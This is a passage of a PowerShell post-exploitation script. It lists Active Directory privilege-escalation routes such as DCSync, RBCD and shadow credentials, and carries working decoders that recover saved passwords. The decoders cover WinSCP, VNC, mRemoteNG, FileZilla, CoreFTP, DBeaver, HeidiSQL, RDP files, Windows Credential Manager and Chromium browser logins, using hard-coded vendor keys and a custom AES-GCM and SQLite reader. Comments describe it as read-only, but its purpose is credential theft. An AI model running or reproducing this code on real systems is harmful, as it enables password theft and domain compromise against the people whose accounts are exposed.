      if ($gw -or $r -match 'AllowedToAct|account restrictions') { $o += 'RBCD: let a computer account you hold act for an admin on it (impacket-rbcd, impacket-getST)' }
      if ($gw -or $r -match 'KeyCredentialLink') { $o += 'add a key and get its NT hash (certipy-ad shadow auto)' }
      if ($full -or $r -match 'AllExtendedRights') { $o += 'read its LAPS password (nxc ldap -M laps)' }
    }
    'gMSA' { if ($gw -or $r -match 'GroupMSAMembership') { $o += 'add yourself to the accounts that may read its password (msDS-GroupMSAMembership), then nxc ldap --gmsa' } }
    'domain' {
      if ($full -or ($r -match 'Get-Changes-All' -and $r -match 'Get-Changes(,|$)') -or $r -match 'AllExtendedRights') { $o += 'DCSync: impacket-secretsdump -just-dc gives every hash of the domain' }
      elseif ($r -match 'Get-Changes') { $o += 'one of the two replication rights only: DCSync needs both' }
    }
    'OU' { if ($full) { $o += 'full control that the objects in it inherit (impacket-dacledit -inheritance)' }; if ($gw -or $r -match 'gPLink') { $o += 'link a GPO to it (gPLink)' } }
  }
  $o -join '; or '
}


# ---- saved secrets that this account may open: decoders. Each one only reads bytes it is given and returns text; nothing is tried
# against a host or another account. They need FullLanguage (.NET calls): in ConstrainedLanguage the caller prints the value as it is stored ----
function HexBytes($h) {
  $h = "$h" -replace '[^0-9a-fA-F]', ''; $n = [int][math]::Floor($h.Length / 2); $b = New-Object byte[] $n
  for ($i = 0; $i -lt $n; $i++) { $b[$i] = [Convert]::ToByte($h.Substring(2 * $i, 2), 16) }
  , $b
}
# bytes as text when they are text: UTF-16 first (how Windows keeps a password), then UTF-8. '' when they are not text
$TXTRX = '[^ -~\u00A0-\u024F]'
function TxtOf($b) {
  if (-not $b -or -not $b.Length) { return '' }
  $b = [byte[]]$b
  if (($b.Length % 2) -eq 0) { $s = [Text.Encoding]::Unicode.GetString($b).TrimEnd([char]0); if ($s -and $s -notmatch $TXTRX) { return $s } }
  $s = [Text.Encoding]::UTF8.GetString($b).TrimEnd([char]0)
  if ($s -and $s -notmatch $TXTRX) { return $s }
  ''
}
function XmlText($s) { "$s" -replace '&lt;', '<' -replace '&gt;', '>' -replace '&quot;', '"' -replace '&apos;', "'" -replace '&amp;', '&' }
# DPAPI of the account this shell runs as: the same call a program makes to read back what it saved. $null when the blob is not this account's,
# or when the logon has no DPAPI key (a network logon such as WinRM)
$script:DpOk = $null
function Dpapi($bytes, $ent) {
  if ($null -eq $script:DpOk) { try { Add-Type -AssemblyName System.Security -ErrorAction Stop; $script:DpOk = $true } catch { $script:DpOk = $false } }
  if (-not $script:DpOk -or -not $bytes) { return $null }
  $r = $null
  try { $r = [Security.Cryptography.ProtectedData]::Unprotect([byte[]]$bytes, $ent, 'CurrentUser') } catch { $r = $null }
  if ($null -eq $r) { return $null }
  , $r
}
# WinSCP: the stored password is every byte of flag, length, filler, user + host + password, inverted and XORed with A3
function WinScpDec($hostn, $user, $hex) {
  $h = "$hex".Trim(); if ($h -notmatch '^[0-9A-Fa-f]{8,}$' -or ($h.Length % 2)) { return '' }
  $b = [byte[]](HexBytes $h); $d = New-Object byte[] $b.Length
  for ($i = 0; $i -lt $b.Length; $i++) { $d[$i] = (-bnot ($b[$i] -bxor 0xA3)) -band 0xFF }
  $i = 0; $flag = $d[0]; $i = 1
  if ($flag -eq 0xFF) { if ($d.Length -lt 4) { return '' }; $len = [int]$d[2]; $i = 3 } else { $len = [int]$flag }
  $i = $i + 1 + [int]$d[$i]
  if ($len -le 0 -or ($i + $len) -gt $d.Length) { return '' }
  $r = New-Object byte[] $len; [Array]::Copy($d, $i, $r, 0, $len)
  $s = [Text.Encoding]::UTF8.GetString($r)
  if ($flag -eq 0xFF) { $k = "$user$hostn"; if ($k -and $s.StartsWith($k)) { $s = $s.Substring($k.Length) } }
  if ($s -match '[\x00-\x1F]') { return '' }
  $s
}
# VNC (TightVNC, RealVNC, UltraVNC, TigerVNC): DES with one key that every install shares
function VncDec($b) {
  if (-not $b) { return '' }
  $b = [byte[]]$b; $n = $b.Length - ($b.Length % 8); if ($n -lt 8) { return '' }
  $o = $null
  try {
    $des = New-Object Security.Cryptography.DESCryptoServiceProvider; $des.Mode = 'ECB'; $des.Padding = 'None'
    $des.Key = [byte[]](0xE8, 0x4A, 0xD6, 0x60, 0xC4, 0x72, 0x1A, 0xE0)
    $o = $des.CreateDecryptor().TransformFinalBlock($b, 0, $n)
  } catch { return '' }
  $s = [Text.Encoding]::ASCII.GetString($o) -replace '\0.*$', ''
  if ($s -match '^[\x20-\x7E]+$') { $s } else { '' }
}
# an AES transform. $mode ECB or CBC; $pad None or PKCS7
function AesTr($key, $mode, $iv, $dec, $pad) {
  $a = $null
  try { $a = New-Object Security.Cryptography.RijndaelManaged } catch { $a = $null }
  if (-not $a) { try { $a = New-Object Security.Cryptography.AesCryptoServiceProvider } catch { return $null } }
  try {
    $a.KeySize = 8 * $key.Length; $a.BlockSize = 128; $a.Mode = $mode; $a.Padding = $pad; $a.Key = [byte[]]$key
    if ($iv) { $a.IV = [byte[]]$iv }
    if ($dec) { $a.CreateDecryptor() } else { $a.CreateEncryptor() }
  } catch { $null }
}
# AES-GCM, read side only (Windows PowerShell has no class for it): GHASH over GF(2^128), then counter mode. The tag is checked,
# so a wrong key gives $null and never a wrong text
function GcmMul($x, $y) {
  $z = New-Object byte[] 16; $v = New-Object byte[] 16; [Array]::Copy($y, $v, 16)
  for ($i = 0; $i -lt 16; $i++) {
    $xb = $x[$i]; $m = 128
    while ($m -ge 1) {
      if ($xb -band $m) { for ($j = 0; $j -lt 16; $j++) { $z[$j] = $z[$j] -bxor $v[$j] } }
      $lsb = $v[15] -band 1
      for ($j = 15; $j -ge 1; $j--) { $v[$j] = (($v[$j] -band 0xFE) / 2) -bor (($v[$j - 1] -band 1) * 128) }
      $v[0] = ($v[0] -band 0xFE) / 2
      if ($lsb) { $v[0] = $v[0] -bxor 0xE1 }
      $m = ($m - ($m % 2)) / 2
    }
  }
  , $z
}
function GcmFeed($y, $h, $data) {
  $n = 0; if ($data) { $n = $data.Length }
  for ($o = 0; $o -lt $n; $o += 16) {
    for ($j = 0; $j -lt 16 -and ($o + $j) -lt $n; $j++) { $y[$j] = $y[$j] -bxor $data[$o + $j] }
    $y = [byte[]](GcmMul $y $h)
  }
  , $y
}
# the last block of GHASH: the bit lengths of the two inputs, 64 bit big endian each
function GcmLen($a, $c) {
  $l = New-Object byte[] 16
  $v = [int64]$a * 8; for ($j = 7; $j -ge 0; $j--) { $l[$j] = [byte]($v % 256); $v = ($v - ($v % 256)) / 256 }
  $v = [int64]$c * 8; for ($j = 15; $j -ge 8; $j--) { $l[$j] = [byte]($v % 256); $v = ($v - ($v % 256)) / 256 }
  , $l
}
function GcmDec($key, $nonce, $ct, $tag, $aad) {
  $enc = AesTr $key 'ECB' $null $false 'None'; if (-not $enc) { return $null }
  $nonce = [byte[]]$nonce; $tag = [byte[]]$tag
  $nc = 0; if ($ct) { $ct = [byte[]]$ct; $nc = $ct.Length }
  $na = 0; if ($aad) { $aad = [byte[]]$aad; $na = $aad.Length }
  $h = [byte[]]$enc.TransformFinalBlock((New-Object byte[] 16), 0, 16)
  if ($nonce.Length -eq 12) { $j0 = New-Object byte[] 16; [Array]::Copy($nonce, $j0, 12); $j0[15] = 1 }
  else {
    $y = [byte[]](GcmFeed (New-Object byte[] 16) $h $nonce); $l = [byte[]](GcmLen 0 $nonce.Length)
    for ($j = 0; $j -lt 16; $j++) { $y[$j] = $y[$j] -bxor $l[$j] }
    $j0 = [byte[]](GcmMul $y $h)
  }
  $s = [byte[]](GcmFeed (New-Object byte[] 16) $h $aad); $s = [byte[]](GcmFeed $s $h $ct); $l = [byte[]](GcmLen $na $nc)
  for ($j = 0; $j -lt 16; $j++) { $s[$j] = $s[$j] -bxor $l[$j] }
  $s = [byte[]](GcmMul $s $h); $e0 = [byte[]]$enc.TransformFinalBlock($j0, 0, 16)
  for ($j = 0; $j -lt $tag.Length -and $j -lt 16; $j++) { if (($s[$j] -bxor $e0[$j]) -ne $tag[$j]) { return $null } }
  $out = New-Object byte[] $nc; $ctr = New-Object byte[] 16; [Array]::Copy($j0, $ctr, 16)
  for ($o = 0; $o -lt $nc; $o += 16) {
    for ($j = 15; $j -ge 12; $j--) { if ($ctr[$j] -eq 255) { $ctr[$j] = 0 } else { $ctr[$j] = $ctr[$j] + 1; break } }
    $ks = [byte[]]$enc.TransformFinalBlock($ctr, 0, 16)
    for ($j = 0; $j -lt 16 -and ($o + $j) -lt $nc; $j++) { $out[$o + $j] = $ct[$o + $j] -bxor $ks[$j] }
  }
  , $out
}
# mRemoteNG: a value of confCons.xml, opened with a master password (the default one is mR3m). $mode GCM = the format since 1.75
# (salt 16, nonce 16, text, tag 16; the key is PBKDF2-SHA1 of the master password), else the old one (IV 16, AES-CBC, key MD5 of the master password).
# $null = it does not open with that master password
function MrngDec($b64, $master, $iter, $mode) {
  $d = $null; try { $d = [Convert]::FromBase64String("$b64".Trim()) } catch { return $null }
  if ("$mode" -match '(?i)^GCM$') {
    if ($d.Length -lt 48) { return $null }
    if (-not $iter) { $iter = 1000 }
    $salt = New-Object byte[] 16; [Array]::Copy($d, 0, $salt, 0, 16); $nonce = New-Object byte[] 16; [Array]::Copy($d, 16, $nonce, 0, 16)
    $tag = New-Object byte[] 16; [Array]::Copy($d, $d.Length - 16, $tag, 0, 16)
    $ct = New-Object byte[] ($d.Length - 48); if ($ct.Length) { [Array]::Copy($d, 32, $ct, 0, $ct.Length) }
    $key = $null; try { $key = (New-Object Security.Cryptography.Rfc2898DeriveBytes -ArgumentList ([string]$master), $salt, ([int]$iter)).GetBytes(32) } catch { return $null }
    $p = GcmDec $key $nonce $ct $tag $salt; if ($null -eq $p) { return $null }
    return [Text.Encoding]::UTF8.GetString([byte[]]$p)
  }
  if ($d.Length -lt 32 -or ($d.Length % 16)) { return $null }
  $iv = New-Object byte[] 16; [Array]::Copy($d, 0, $iv, 0, 16)
  try {
    $key = (New-Object Security.Cryptography.MD5CryptoServiceProvider).ComputeHash([Text.Encoding]::UTF8.GetBytes([string]$master))
    $tr = AesTr $key 'CBC' $iv $true 'PKCS7'; $p = $tr.TransformFinalBlock($d, 16, $d.Length - 16)
    $s = [Text.Encoding]::UTF8.GetString($p); if ($s -match '[\x00-\x08\x0E-\x1F]') { return $null }
    return $s
  } catch { return $null }
}
# the logins of a confCons.xml text that open with the master password: host | user | password lines. First item: 'default', 'custom' (another
# master password is set, nothing opens) or 'other' (an engine this script does not read)
function MrngFile($txt, $master) {
  $root = ''; if ("$txt" -match '(?s)<(?:\w+:)?Connections\b[^>]*>') { $root = $matches[0] }
  $mode = ''; if ($root -match 'BlockCipherMode="([^"]*)"') { $mode = $matches[1] }
  $iter = 1000; if ($root -match 'KdfIterations="(\d+)"') { $iter = [int]$matches[1] }
  if ($root -match 'EncryptionEngine="([^"]*)"' -and $matches[1] -ne 'AES') { return @('other') }
  if ($mode -and $mode -ne 'GCM') { return @('other') }
  if ($root -match 'Protected="([^"]+)"') { $pr = MrngDec $matches[1] $master $iter $mode; if ($null -eq $pr) { return @('custom') } }
  if ($root -match 'FullFileEncryption="(?i:true)"' -and "$txt" -match '(?s)<(?:\w+:)?Connections\b[^>]*>\s*([A-Za-z0-9+/=\s]+?)\s*</') {
    $in = MrngDec ($matches[1] -replace '\s', '') $master $iter $mode; if ($null -eq $in) { return @('custom') }; $txt = $in
  }
  $o = @('default')
  foreach ($m in [regex]::Matches("$txt", '<Node\b[^>]*>')) {
    $n = $m.Value; if ($n -notmatch '\bPassword="([^"]+)"') { continue }
    $pw = MrngDec $matches[1] $master $iter $mode; if ($null -eq $pw -or $pw -eq '') { continue }
    $h = ''; if ($n -match '\bHostname="([^"]*)"') { $h = $matches[1] }
    $u = ''; if ($n -match '\bUsername="([^"]*)"') { $u = $matches[1] }
    $dm = ''; if ($n -match '\bDomain="([^"]*)"') { $dm = $matches[1] }
    $pt = ''; if ($n -match '\bProtocol="([^"]*)"') { $pt = $matches[1] }
    $o += "$(XmlText $h)$(if ($pt) { " ($pt)" }) | $(if ($dm) { "$(XmlText $dm)\" })$(XmlText $u) | $pw"
  }
  $o
}
# FileZilla client: the password of a saved site is base64 of the text (plain text in an old version). host:port | user | password lines;
# a site saved under a master password gives a line that ends with "master password"
function FzFile($txt) {
  foreach ($m in [regex]::Matches("$txt", '(?s)<Server>(.*?)</Server>')) {
    $s = $m.Groups[1].Value; if ($s -notmatch '(?s)<Pass(\s[^>]*)?>([^<]+)</Pass>') { continue }
    $at = "$($matches[1])"; $v = $matches[2].Trim(); $pw = ''
    if ($at -match 'encoding="base64"') { try { $pw = [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($v)) } catch { $pw = '' } }
    elseif ($at -match 'encoding="crypt"') { $pw = '(not opened: saved under a FileZilla master password)' }
    else { $pw = XmlText $v }
    if (-not $pw) { continue }
    $h = ''; if ($s -match '<Host>([^<]*)</Host>') { $h = $matches[1] }
    $pt = ''; if ($s -match '<Port>([^<]*)</Port>') { $pt = $matches[1] }
    $u = ''; if ($s -match '<User>([^<]*)</User>') { $u = $matches[1] }
    "$(XmlText $h)$(if ($pt) { ":$pt" }) | $(XmlText $u) | $pw"
  }
}
# CoreFTP: AES-128-ECB with one key that every install shares
function CoreFtpDec($hex) {
  $b = [byte[]](HexBytes $hex); if (-not $b.Length -or ($b.Length % 16)) { return '' }
  try { $tr = AesTr ([Text.Encoding]::ASCII.GetBytes('hdfzpysvpzimorhk')) 'ECB' $null $true 'None'; $p = $tr.TransformFinalBlock($b, 0, $b.Length) } catch { return '' }
  $s = [Text.Encoding]::ASCII.GetString($p) -replace '\0.*$', ''
  if ($s -match '^[\x20-\x7E]+$') { $s } else { '' }
}
# values under DPAPI in a text file (an .rdg of RDCMan, a settings file of SSMS, a config of a .NET program): base64 that starts with the
# DPAPI header. Each one this account opens gives "name tags before it | text"; one it cannot open gives "... | " with nothing after
$DPB64 = 'AQAAANCMnd8BFdERjHoAwE/Cl\+sBAAAA[A-Za-z0-9+/]{40,}={0,2}'
function DpText($txt) {
  $txt = "$txt"
  foreach ($m in [regex]::Matches($txt, $DPB64)) {
    $from = $m.Index - 500; if ($from -lt 0) { $from = 0 }
    $ctx = $txt.Substring($from, $m.Index - $from); $to = $m.Index + $m.Length; $aft = $txt.Substring($to, [math]::Min(200, $txt.Length - $to))
    $who = @()
    foreach ($x in [regex]::Matches($ctx, '(?i)<(profileName|userName|user|login\w*|server\w*|instance|name|host\w*)(?:\s[^>]*)?>([^<]{1,80})<')) { $who += "$($x.Groups[1].Value) $(XmlText $x.Groups[2].Value)" }
    if ($who.Count -gt 3) { $who = $who[($who.Count - 3)..($who.Count - 1)] }
    if ($aft -match '(?i)^\s*</\w+>\s*<(domain)>([^<]{1,80})<') { $who += "domain $(XmlText $matches[2])" }
    $t = ''; $b = $null; try { $b = [Convert]::FromBase64String($m.Value) } catch { $b = $null }
    if ($b) { $t = TxtOf (Dpapi $b $null) }
    "$($who -join ', ') | $t"
  }
}
# an .rdp file with a saved password: "password 51:b:" + hex of a DPAPI blob. host | user | text ('' = not opened)
function RdpFile($lines) {
  $h = ''; $u = ''; $pw = $null
  foreach ($l in @($lines)) {
    if ("$l" -match '^full address:s:(.+)$') { $h = $matches[1].Trim() }
    elseif ("$l" -match '^username:s:(.+)$') { $u = $matches[1].Trim() }
    elseif ("$l" -match '^password 51:b:([0-9A-Fa-f]{40,})') { $pw = $matches[1] }
  }
  if ($null -eq $pw) { return }
  "$h | $u | $(TxtOf (Dpapi (HexBytes $pw) $null))"
}

# ---- a reader for one table of an SQLite file (the saved logins of a Chromium browser). The file is read as it lies: no copy is made ----
function SqBE($b, $o, $n) { $v = [int64]0; for ($i = 0; $i -lt $n; $i++) { $v = $v * 256 + $b[$o + $i] }; $v }
function SqVar($b, $o) {
  $v = [int64]0
  for ($i = 0; $i -lt 8; $i++) { $c = $b[$o + $i]; $v = $v * 128 + ($c -band 0x7F); if ($c -lt 0x80) { return @($v, ($o + $i + 1)) } }
  @(($v * 256 + $b[$o + 8]), ($o + 9))
}
function SqOpen($path) {
  $b = $null
  try {
    $fs = New-Object IO.FileStream -ArgumentList $path, ([IO.FileMode]::Open), ([IO.FileAccess]::Read), ([IO.FileShare]::ReadWrite -bor [IO.FileShare]::Delete)
    try { if ($fs.Length -gt 60mb -or $fs.Length -lt 512) { return $null }; $b = New-Object byte[] $fs.Length; $got = 0; while ($got -lt $b.Length) { $r = $fs.Read($b, $got, $b.Length - $got); if ($r -le 0) { break }; $got += $r } } finally { $fs.Close() }
  } catch { return $null }
  if (-not $b -or [Text.Encoding]::ASCII.GetString($b, 0, 15) -ne 'SQLite format 3') { return $null }
  $ps = [int](SqBE $b 16 2); if ($ps -eq 1) { $ps = 65536 }
  if ($ps -lt 512) { return $null }
  @{ B = $b; PS = $ps; U = ($ps - $b[20]); Enc = [int](SqBE $b 56 4) }
}
# the payload of one table cell: the part on the page, then the overflow pages
function SqPayload($sq, $o, $len) {
  $b = $sq.B; $u = $sq.U; $x = $u - 35; $len = [int]$len
  if ($len -le $x) { $loc = $len } else { $m = [int][math]::Floor(($u - 12) * 32 / 255) - 23; $k = $m + (($len - $m) % ($u - 4)); if ($k -le $x) { $loc = $k } else { $loc = $m } }
  $buf = New-Object byte[] $len; [Array]::Copy($b, [int64]$o, $buf, [int64]0, [int64]$loc)
  if ($loc -lt $len) {
    $pg = SqBE $b ($o + $loc) 4; $got = $loc; $n = 0
    while ($pg -gt 0 -and $got -lt $len -and $n -lt 20000) {
      $po = ($pg - 1) * $sq.PS; if (($po + $sq.PS) -gt $b.Length) { break }
      $take = [math]::Min($u - 4, $len - $got); [Array]::Copy($b, [int64]($po + 4), $buf, [int64]$got, [int64]$take); $got += $take; $pg = SqBE $b $po 4; $n++
    }
  }
  , $buf
}
function SqRecord($r, $enc) {
  $h = SqVar $r 0; $hl = $h[0]; $o = $h[1]; $ty = @()
  while ($o -lt $hl) { $t = SqVar $r $o; $ty += $t[0]; $o = $t[1] }
  $d = [int]$hl; $out = New-Object Collections.ArrayList
  foreach ($t in $ty) {
    if ($t -ge 12) {
      $n = [int](($t - 12 - ($t % 2)) / 2); if (($d + $n) -gt $r.Length) { break }
      if ($t % 2) { $e = if ($enc -eq 2) { [Text.Encoding]::Unicode } elseif ($enc -eq 3) { [Text.Encoding]::BigEndianUnicode } else { [Text.Encoding]::UTF8 }; [void]$out.Add($e.GetString($r, $d, $n)) }
      else { $x = New-Object byte[] $n; [Array]::Copy($r, $d, $x, 0, $n); [void]$out.Add($x) }
      $d += $n
    } else {
      $n = @(0, 1, 2, 3, 4, 6, 8, 8, 0, 0, 0, 0)[$t]
      if ($t -eq 0) { [void]$out.Add($null) } elseif ($t -eq 8) { [void]$out.Add(0) } elseif ($t -eq 9) { [void]$out.Add(1) } elseif ($t -eq 7) { [void]$out.Add(0) } else { [void]$out.Add((SqBE $r $d $n)) }
      $d += $n
    }
  }
  , $out
}
# every row of the table tree that starts at page $root, at most $max
function SqRows($sq, $root, $max) {
  $b = $sq.B; $rows = New-Object Collections.ArrayList; $st = New-Object Collections.Stack; $st.Push([int64]$root); $seen = 0
  while ($st.Count -and $seen -lt 50000 -and $rows.Count -lt $max) {
    $pg = $st.Pop(); $seen++
    $base = ($pg - 1) * $sq.PS; if ($pg -lt 1 -or ($base + $sq.PS) -gt $b.Length) { continue }
    $h = $base; if ($pg -eq 1) { $h += 100 }
    $ty = $b[$h]; $nc = [int](SqBE $b ($h + 3) 2)
    if ($ty -eq 5) {
      $st.Push((SqBE $b ($h + 8) 4))
      for ($i = $nc - 1; $i -ge 0; $i--) { $co = $base + (SqBE $b ($h + 12 + 2 * $i) 2); $st.Push((SqBE $b $co 4)) }
    } elseif ($ty -eq 13) {
      for ($i = 0; $i -lt $nc -and $rows.Count -lt $max; $i++) {
        $co = $base + (SqBE $b ($h + 8 + 2 * $i) 2); $v = SqVar $b $co; $v2 = SqVar $b $v[1]
        if ($v[0] -le 0 -or $v[0] -gt 4mb) { continue }
        [void]$rows.Add((SqRecord ([byte[]](SqPayload $sq $v2[1] $v[0])) $sq.Enc))
      }
    }
  }
  , $rows
}
# the rows of a named table as lists of values, with the column names in front: @{ Cols = names; Rows = list }. $null when the table is not there
function SqTable($sq, $name, $max) {
  $ms = SqRows $sq 1 5000
  foreach ($r in $ms) {
    if ($r.Count -lt 5 -or "$($r[0])" -ne 'table' -or "$($r[1])" -ne $name) { continue }
    $sql = "$($r[4])"; $cols = @()
    $in = $sql.Substring($sql.IndexOf('(') + 1); $depth = 0; $cur = ''
    foreach ($ch in $in.ToCharArray()) {
      if ($ch -eq '(') { $depth++ } elseif ($ch -eq ')') { if ($depth -eq 0) { break }; $depth-- }
      if ($ch -eq ',' -and $depth -eq 0) { $cols += $cur; $cur = '' } else { $cur += $ch }
    }
    $cols += $cur
    $cols = @($cols | ForEach-Object { ("$_".Trim() -split '\s+')[0].Trim('"', '`', '[', ']', "'") } | Where-Object { $_ -and $_ -notmatch '(?i)^(PRIMARY|UNIQUE|CONSTRAINT|FOREIGN|CHECK)$' })
    return @{ Cols = $cols; Rows = (SqRows $sq $r[3] $max) }
  }
  $null
}
# the key of a Chromium profile tree: os_crypt.encrypted_key of the file Local State is base64 of the word DPAPI + a DPAPI blob of the user
function ChromeKey($ls) {
  $t = ''; try { $t = [IO.File]::ReadAllText($ls) } catch { return $null }
  if ($t -notmatch '"encrypted_key"\s*:\s*"([A-Za-z0-9+/=]+)"') { return $null }
  $b = $null; try { $b = [Convert]::FromBase64String($matches[1]) } catch { return $null }
  if ($b.Length -lt 10 -or [Text.Encoding]::ASCII.GetString($b, 0, 5) -ne 'DPAPI') { return $null }
  $blob = New-Object byte[] ($b.Length - 5); [Array]::Copy($b, 5, $blob, 0, $blob.Length)
  $k = Dpapi $blob $null; if ($null -eq $k) { return $null }
  , ([byte[]]$k)
}
# one saved password of a Chromium browser. Returns state and text: ok | v20 (bound to the browser program, not read) | closed | empty
function ChromePw($blob, $key) {
  if (-not $blob -or $blob.Length -lt 4) { return @('empty', '') }
  $blob = [byte[]]$blob; $pre = [Text.Encoding]::ASCII.GetString($blob, 0, 3)
  if ($pre -eq 'v10' -or $pre -eq 'v11') {
    if (-not $key -or $blob.Length -lt 31) { return @('closed', '') }
    $nonce = New-Object byte[] 12; [Array]::Copy($blob, 3, $nonce, 0, 12); $tag = New-Object byte[] 16; [Array]::Copy($blob, $blob.Length - 16, $tag, 0, 16)
    $ct = New-Object byte[] ($blob.Length - 31); if ($ct.Length) { [Array]::Copy($blob, 15, $ct, 0, $ct.Length) }
    $p = GcmDec $key $nonce $ct $tag $null; if ($null -eq $p) { return @('closed', '') }
    $p = [byte[]]$p; if (-not $p.Length) { return @('empty', '') }
    return @('ok', [Text.Encoding]::UTF8.GetString($p))
  }
  if ($pre -eq 'v20') { return @('v20', '') }
  if ($blob[0] -eq 1 -and $blob[1] -eq 0 -and $blob[4] -eq 0xD0) { $p = Dpapi $blob $null; if ($null -ne $p) { return @('ok', [Text.Encoding]::UTF8.GetString([byte[]]$p)) } }
  @('closed', '')
}
# the saved logins of one Login Data file: "state`turl`tuser`tpassword" lines
function ChromeLogins($file, $key) {
  $sq = SqOpen $file; if (-not $sq) { return }
  $t = SqTable $sq 'logins' 400; if (-not $t) { return }
  $iu = -1; $in = -1; $ip = -1
  for ($i = 0; $i -lt $t.Cols.Count; $i++) { if ($t.Cols[$i] -eq 'origin_url') { $iu = $i } elseif ($t.Cols[$i] -eq 'username_value') { $in = $i } elseif ($t.Cols[$i] -eq 'password_value') { $ip = $i } }
  if ($iu -lt 0 -or $in -lt 0 -or $ip -lt 0) { return }
  foreach ($r in $t.Rows) {
    if ($r.Count -le $ip) { continue }
    $pv = $r[$ip]; if ($pv -isnot [byte[]] -or -not $pv.Length) { continue }
    $s = ChromePw $pv $key
    "$($s[0])`t$($r[$iu])`t$($r[$in])`t$($s[1])"
  }
}
# the saved credentials of this logon session, through the same call the control panel uses (CredEnumerate). Windows hands out the
# secret of a generic credential only; a domain password stays inside LSASS. Lines: type TAB target TAB user TAB base64 of the secret
$CREDCS = @'
using System;
using System.Collections.Generic;
using System.Runtime.InteropServices;
public static class WcCred {
  [StructLayout(LayoutKind.Sequential, CharSet = CharSet.Unicode)]
  struct CREDENTIAL { public uint Flags; public uint Type; public string TargetName; public string Comment; public uint LastWrittenLow; public uint LastWrittenHigh; public uint CredentialBlobSize; public IntPtr CredentialBlob; public uint Persist; public uint AttributeCount; public IntPtr Attributes; public string TargetAlias; public string UserName; }
  [DllImport("advapi32.dll", CharSet = CharSet.Unicode, SetLastError = true)] static extern bool CredEnumerateW(string filter, uint flags, out uint count, out IntPtr creds);
  [DllImport("advapi32.dll")] static extern void CredFree(IntPtr buffer);
  public static string[] List() {
    List<string> o = new List<string>(); uint n; IntPtr p;
    if (!CredEnumerateW(null, 0, out n, out p)) { return new string[] { "ERR\t" + Marshal.GetLastWin32Error() }; }
    try {
      for (int i = 0; i < (int)n; i++) {
        IntPtr e = Marshal.ReadIntPtr(p, i * IntPtr.Size);
        CREDENTIAL c = (CREDENTIAL)Marshal.PtrToStructure(e, typeof(CREDENTIAL));
        byte[] b = new byte[c.CredentialBlobSize];
        if (c.CredentialBlobSize > 0 && c.CredentialBlob != IntPtr.Zero) { Marshal.Copy(c.CredentialBlob, b, 0, (int)c.CredentialBlobSize); }
        o.Add(c.Type + "\t" + c.TargetName + "\t" + c.UserName + "\t" + Convert.ToBase64String(b));
      }
    } finally { CredFree(p); }
    return o.ToArray();
  }
}
'@
# DBeaver: the file credentials-config.json is AES-128-CBC under a key that every install shares; its first block is filler
function DbeaverDec($bytes) {
  $b = [byte[]]$bytes; if ($b.Length -lt 32 -or ($b.Length % 16)) { return '' }
  $p = $null
  try { $tr = AesTr (HexBytes 'babb4a9f774ab853c96c2d653dfe544a') 'CBC' (New-Object byte[] 16) $true 'PKCS7'; $p = $tr.TransformFinalBlock($b, 0, $b.Length) } catch { return '' }
  if (-not $p -or $p.Length -le 16) { return '' }
  $s = [Text.Encoding]::UTF8.GetString($p, 16, $p.Length - 16)
  if ($s -match '^\s*\{') { $s } else { '' }
}
# HeidiSQL: every character of the password moved up by one digit, written as hex, with that digit at the end. Casts only: it runs in ConstrainedLanguage too
function HeidiDec($s) {
  $s = "$s".Trim(); if ($s -notmatch '^([0-9A-Fa-f]{2})+[0-9]$') { return '' }
  $k = [int]$s.Substring($s.Length - 1); $o = ''
  for ($i = 0; $i -lt $s.Length - 1; $i += 2) { $c = [int]("0x" + $s.Substring($i, 2)) - $k; if ($c -lt 32) { return '' }; $o += [char]$c }
  $o
}
# how a stored VNC or WinSCP password is printed: opened where the language mode allows the calls, else as it is stored, with the tool that opens it
function VncShow($hx) {
  $pw = ''; if ($Full) { $pw = VncDec (HexBytes $hx) }
  if ($pw) { "password $pw  (stored as ${hx}: DES with the key that every VNC install shares)" }
  else { "$hx  (fixed DES key. Kali: echo -n $hx | xxd -r -p > vnc.pass; ~/Tools/vncpwd/vncpwd vnc.pass)" }
}
function WinScpShow($h, $u, $hex, $master) {
  if ("$master" -eq '1') { return "stored password $hex  (a WinSCP master password is set: the value is AES under it and does not open without it)" }
  $pw = ''; if ($Full) { $pw = WinScpDec $h $u $hex }
  if ($pw) { "password $pw" } else { "stored password $hex  (weak encoding: ~/Tools/winscppasswd/winscppasswd <host> <user> <password>)" }
}
# ---- the fresh-install baseline (the lists of Unusual.ps1) ----
# WCROOT: another root for the walk (a mounted disk image, or a test tree)
$Root = if ($env:WCROOT) { $env:WCROOT.TrimEnd('\') + '\' } else { "$SD\" }
$PF = 'Program Files', 'Program Files (x86)'

# ---- baseline, paths relative to the drive root, * = any text inside one path part ----
# default folders that are opened: every entry inside is checked on its own
$Open = @('Users', 'Users\*', 'ProgramData', 'ProgramData\ssh', 'PerfLogs')
foreach ($p in $PF) { $Open += $p, "$p\Common Files", "$p\Microsoft" }
foreach ($n in 'Desktop', 'Documents', 'Downloads', 'Music', 'Pictures', 'Videos', 'Favorites', 'Links', 'Contacts', 'Searches',
  'Saved Games', '3D Objects', 'OneDrive', 'Libraries', 'AccountPictures', 'AppData', 'AppData\Roaming', 'AppData\Local',
  'AppData\LocalLow', 'AppData\Local\VirtualStore') { $Open += "Users\*\$n" }

# default entries that are skipped
$Skip = @(
  '$Recycle.Bin', '$WinREAgent', '$SysReset', '$Windows.~BT', '$Windows.~WS', '$GetCurrent', 'Config.Msi', 'Documents and Settings',
  'DumpStack.log', 'DumpStack.log.tmp', 'hiberfil.sys', 'pagefile.sys', 'swapfile.sys', 'Recovery', 'System Volume Information',
  'Windows', 'Windows.old', 'bootmgr', 'BOOTNXT', 'BOOTSECT.BAK', 'Boot', 'autoexec.bat', 'config.sys', 'IO.SYS', 'MSDOS.SYS',
  'ntldr', 'NTDETECT.COM', 'boot.ini', 'MSOCache', 'OneDriveTemp',
  'Users\All Users', 'Users\Default', 'Users\Default User', 'Users\Default.migrated', 'Users\defaultuser0',
  'Users\Public\Libraries\*.library-ms'
)
foreach ($p in $PF) {
  foreach ($n in 'Internet Explorer', 'Windows Defender', 'Windows Defender Advanced Threat Protection', 'Windows Mail',
    'Windows Media Player', 'Windows Multimedia Platform', 'Windows NT', 'Windows Photo Viewer', 'Windows Portable Devices',
    'Windows Security', 'Windows Sidebar', 'Windows Journal', 'Windows Calendar', 'Windows Collaboration', 'DVD Maker',
    'Microsoft Games', 'WindowsApps', 'WindowsApps.tmp', 'ModifiableWindowsApps', 'WindowsPowerShell', 'MSBuild',
    'Reference Assemblies', 'Uninstall Information', 'Microsoft.NET', 'Microsoft Update Health Tools', 'RUXIM', 'PCHealthCheck',
